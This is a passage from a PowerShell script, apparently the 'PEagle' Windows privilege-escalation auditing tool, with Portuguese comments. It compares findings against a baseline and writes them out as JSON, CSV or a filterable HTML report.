        $script:Findings | ForEach-Object { $currKeys.Add("$($_.Section)|$($_.Check)|$($_.Message)") | Out-Null }

        $newFindings  = $script:Findings | Where-Object { -not $prevKeys.Contains("$($_.Section)|$($_.Check)|$($_.Message)") }
        $fixedFindings = $prev | Where-Object { -not $currKeys.Contains("$($_.Section)|$($_.Check)|$($_.Message)") }

        Write-Host ""
        if ($newFindings.Count -gt 0) {
            Write-Host ("  [+] {0} finding(s) NOVOS (nao estavam no baseline):" -f $newFindings.Count) -ForegroundColor Red
            $newFindings | ForEach-Object {
                $col = if ($_.Severity -eq "CRITICAL") { "Red" } elseif ($_.Severity -eq "HIGH") { "Yellow" } else { "Magenta" }
                Write-Host ("    + [{0}] {1} — {2}" -f $_.Severity, $_.Check, $_.Message) -ForegroundColor $col
            }
        } else { Write-Host "  [+] Nenhum finding novo." -ForegroundColor Green }

        Write-Host ""
        if ($fixedFindings.Count -gt 0) {
            Write-Host ("  [-] {0} finding(s) CORRIGIDOS (presentes no baseline, ausentes agora):" -f $fixedFindings.Count) -ForegroundColor Green
            $fixedFindings | ForEach-Object {
                Write-Host ("    - [{0}] {1} — {2}" -f $_.Severity, $_.Check, $_.Message) -ForegroundColor DarkGreen
            }
        } else { Write-Host "  [-] Nenhum finding corrigido." -ForegroundColor DarkYellow }
        Write-Host ""
    } catch { Write-Host "  Erro ao processar baseline: $_" -ForegroundColor Red }
    Write-Host "  $line" -ForegroundColor DarkCyan
    Write-Host ""
} elseif ($Compare -ne "") {
    Write-Warning "PEagle: -Compare '$Compare' nao encontrado."
}

# ─── SAIDA ESTRUTURADA ───────────────────────────────────────────────────────
if ($OutputFormat -in @("Json","Csv","Html")) {
    $data = $script:Findings | ForEach-Object {
        [PSCustomObject]@{
            Severity  = $_.Severity
            Section   = $_.Section
            Check     = $_.Check
            Message   = $_.Message
            Timestamp = $_.Timestamp
        }
    }
    if ($OutputFormat -eq "Json") {
        $json = $data | ConvertTo-Json -Depth 3
        if ($OutputFile -ne "") {
            $json | Out-File -FilePath $OutputFile -Encoding UTF8
            Set-RestrictiveAcl $OutputFile
            Write-Host "  JSON: $OutputFile" -ForegroundColor Green
        } else { $json }
    } elseif ($OutputFormat -eq "Csv") {
        if ($OutputFile -ne "") {
            $data | Export-Csv -Path $OutputFile -NoTypeInformation -Encoding UTF8
            Set-RestrictiveAcl $OutputFile
            Write-Host "  CSV: $OutputFile" -ForegroundColor Green
        } else { $data | ConvertTo-Csv -NoTypeInformation }
    } elseif ($OutputFormat -eq "Html") {
        # System.Web nao eh carregado por padrao no processo powershell.exe/pwsh —
        # sem o Add-Type, [System.Web.HttpUtility] lanca "Unable to find type". Com
        # fallback manual caso o assembly nao exista no runtime (ex. PS Core minimo).
        $hasHttpUtility = $false
        try {
            Add-Type -AssemblyName System.Web -ErrorAction Stop
            $hasHttpUtility = $true
        } catch {}
        function script:HEnc {
            param([string]$Text)
            if ($null -eq $Text) { return "" }
            if ($hasHttpUtility) { return [System.Web.HttpUtility]::HtmlEncode($Text) }
            return $Text -replace '&','&amp;' -replace '<','&lt;' -replace '>','&gt;' -replace '"','&quot;'
        }

        $scanDate = Get-Date -Format 'yyyy-MM-dd HH:mm:ss'
        $host_    = $env:COMPUTERNAME
        $user_    = $env:USERNAME
        $rows     = $data | ForEach-Object {
            $sevColor = switch ($_.Severity) {
                "CRITICAL" { "#c0392b" } "HIGH" { "#e67e22" } "MEDIUM" { "#8e44ad" } default { "#2c3e50" }
            }
            $msgEsc = HEnc $_.Message
            "<tr class='sev-$($_.Severity.ToLower())'>
              <td><span class='badge' style='background:$sevColor'>$($_.Severity)</span></td>
              <td>$(HEnc $_.Section)</td>
              <td>$(HEnc $_.Check)</td>
              <td class='msg'>$msgEsc</td>
              <td>$($_.Timestamp.Substring(0,[math]::Min(19,$_.Timestamp.Length)))</td>
            </tr>"
        }
        $critCount = ($data | Where-Object { $_.Severity -eq "CRITICAL" }).Count
        $highCount = ($data | Where-Object { $_.Severity -eq "HIGH"     }).Count
        $medCount  = ($data | Where-Object { $_.Severity -eq "MEDIUM"   }).Count
        $html = @"
<!DOCTYPE html><html lang="pt-BR"><head>
<meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>PEagle Report — $host_</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:'Segoe UI',Arial,sans-serif;background:#0d1117;color:#c9d1d9;font-size:14px}
header{background:#161b22;padding:20px 32px;border-bottom:1px solid #30363d}
header h1{color:#58a6ff;font-size:22px;letter-spacing:.5px}
header p{color:#8b949e;font-size:12px;margin-top:4px}
.summary{display:flex;gap:16px;padding:20px 32px;background:#0d1117}
.card{background:#161b22;border:1px solid #30363d;border-radius:8px;padding:16px 24px;min-width:120px;text-align:center}
.card .num{font-size:36px;font-weight:700}
.card .lbl{font-size:11px;color:#8b949e;text-transform:uppercase;letter-spacing:1px;margin-top:4px}
.crit .num{color:#c0392b} .high .num{color:#e67e22} .med .num{color:#8e44ad} .tot .num{color:#58a6ff}
.toolbar{padding:12px 32px;background:#161b22;border-bottom:1px solid #30363d;display:flex;gap:12px;flex-wrap:wrap}
.toolbar input{background:#0d1117;border:1px solid #30363d;border-radius:6px;color:#c9d1d9;padding:6px 12px;font-size:13px;width:280px}
.toolbar input:focus{outline:none;border-color:#58a6ff}
.btn{background:#21262d;border:1px solid #30363d;border-radius:6px;color:#c9d1d9;padding:6px 14px;cursor:pointer;font-size:12px}
.btn.active{background:#1f6feb;border-color:#1f6feb;color:#fff}
table{width:100%;border-collapse:collapse;font-size:13px}
th{background:#161b22;color:#8b949e;text-align:left;padding:10px 16px;position:sticky;top:0;border-bottom:2px solid #30363d;font-weight:600;text-transform:uppercase;font-size:11px;letter-spacing:.5px}
td{padding:9px 16px;border-bottom:1px solid #21262d;vertical-align:top}
tr:hover td{background:#161b22}
.badge{display:inline-block;padding:2px 8px;border-radius:4px;font-size:11px;font-weight:700;color:#fff;letter-spacing:.5px}
.msg{max-width:460px;word-break:break-word;color:#e6edf3}
.hidden{display:none}
.container{padding:0 0 40px}
</style></head><body>
<header>
  <h1>🦅 PEagle v2.6 — Privilege Escalation Report</h1>
  <p>Host: <strong>$host_</strong> &nbsp;|&nbsp; User: <strong>$user_</strong> &nbsp;|&nbsp; Scan: $scanDate</p>
</header>
<div class="summary">
  <div class="card crit"><div class="num">$critCount</div><div class="lbl">Critical</div></div>
  <div class="card high"><div class="num">$highCount</div><div class="lbl">High</div></div>
  <div class="card med"><div class="num">$medCount</div><div class="lbl">Medium</div></div>
  <div class="card tot"><div class="num">$($critCount+$highCount+$medCount)</div><div class="lbl">Total</div></div>
</div>
<div class="toolbar">
  <input type="text" id="search" placeholder="Filtrar mensagem / check / secao..." oninput="filter()">
  <button class="btn" onclick="filterSev('')" id="btn-all">Todos</button>
  <button class="btn" onclick="filterSev('critical')" id="btn-critical">Critical</button>
  <button class="btn" onclick="filterSev('high')" id="btn-high">High</button>
  <button class="btn" onclick="filterSev('medium')" id="btn-medium">Medium</button>
</div>
<div class="container">
<table id="tbl">
<thead><tr><th>Sev</th><th>Secao</th><th>Check</th><th>Mensagem</th><th>Timestamp</th></tr></thead>
<tbody>
$($rows -join "`n")
</tbody></table></div>
<script>
var activeSev='';
function filterSev(s){
  activeSev=s;
  document.querySelectorAll('.btn').forEach(b=>b.classList.remove('active'));
  document.getElementById('btn-'+(s||'all')).classList.add('active');
  filter();
}
function filter(){
  var q=document.getElementById('search').value.toLowerCase();
  document.querySelectorAll('#tbl tbody tr').forEach(function(r){
    var txt=r.innerText.toLowerCase();
    var sevOk=!activeSev||r.classList.contains('sev-'+activeSev);
    r.classList.toggle('hidden',!(sevOk&&(!q||txt.includes(q))));
  });
}
document.getElementById('btn-all').classList.add('active');
</script></body></html>
"@
        if ($OutputFile -ne "") {
            $html | Out-File -FilePath $OutputFile -Encoding UTF8
            Set-RestrictiveAcl $OutputFile
            Write-Host "  HTML: $OutputFile" -ForegroundColor Green
        } else { $html }
    }
} elseif ($OutputFile -ne "") {
    try { Stop-Transcript | Out-Null } catch {}
    # ACL aplicada aqui — apos fechar o transcript, arquivo nao esta mais aberto
    Set-RestrictiveAcl $OutputFile
    Write-Host "  Output: $OutputFile" -ForegroundColor Green
}
